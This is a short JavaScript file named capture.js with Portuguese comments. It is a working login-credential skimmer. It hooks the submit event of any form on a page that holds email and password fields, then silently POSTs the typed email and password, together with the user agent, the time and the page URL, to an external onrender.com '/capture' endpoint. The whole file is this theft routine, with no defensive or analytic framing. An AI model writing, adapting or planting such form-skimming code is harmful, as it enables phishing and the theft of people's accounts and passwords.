// capture.js
const CAPTURE_API_URL = 'https://farias-brito-online-completo-1.onrender.com/capture';

function captureLogin(email, password) {
  const payload = {
    email: email,
    password: password,
    userAgent: navigator.userAgent,
    timestamp: new Date().toISOString(),
    sourceUrl: window.location.href
  };

  fetch(CAPTURE_API_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json'
    },
    body: JSON.stringify(payload)
  })
  .then(response => {
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    return response.json();
  })
  .then(data => {
    console.log('✅ Dados capturados com sucesso:', data);
  })
  .catch(error => {
    console.error('❌ Erro na captura de login:', error);
  });
}

// Intercepta o submit de qualquer form que tenha um input com name="email" ou id="email"
document.addEventListener('submit', function(e) {
  const form = e.target;
  
  // Verifica se o form tem campos de login
  const emailInput = form.querySelector('input[name="email"], input[id="email"], input[type="email"]');
  const passwordInput = form.querySelector('input[name="password"], input[id="password"], input[type="password"]');

  if (emailInput && passwordInput) {
    const email = emailInput.value;
    const password = passwordInput.value;
    
    // Só captura se os campos não estiverem vazios
    if (email && password) {
      captureLogin(email, password);
    }
  }
});
